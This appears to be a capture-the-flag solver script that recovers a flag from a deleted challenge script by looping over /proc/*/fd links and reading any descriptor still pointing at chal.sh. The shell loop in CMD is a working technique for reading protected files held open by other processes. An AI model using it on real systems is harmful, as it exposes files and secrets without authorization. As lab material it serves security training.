# Solver for permission-denied-3 (stdlib only).
# Idea: chal.sh is deleted by `rm *` but bash still holds its script fd open,
# so /proc/<pid>/fd/<n> -> "/app/chal.sh (deleted)" still exposes the flag line.
import os, re, select, sys, time

CMD = (
    'for p in /proc/[0-9]*; do for f in $p/fd/*; do '
    'case "$(readlink "$f" 2>/dev/null)" in *chal.sh*) cat "$f";; esac; '
    'done; done; echo\n'
).encode()
FLAG_RE = re.compile(rb"Alpaca\{[^}\r\n]*\}")

def main():
    os.write(1, CMD)
    buf = b""
    deadline = time.time() + 15
    while time.time() < deadline:
        r, _, _ = select.select([0], [], [], 1.0)
        if not r:
            if FLAG_RE.search(buf):
                break
            continue
        chunk = os.read(0, 65536)
        if not chunk:
            break
        buf += chunk
        if FLAG_RE.search(buf):
            break
    m = FLAG_RE.search(buf)
    if m:
        sys.stderr.write(m.group(0).decode() + "\n")
        sys.exit(0)
    sys.stderr.write("flag not found; tail: %r\n" % buf[-300:])
    sys.exit(1)

if __name__ == "__main__":
    main()
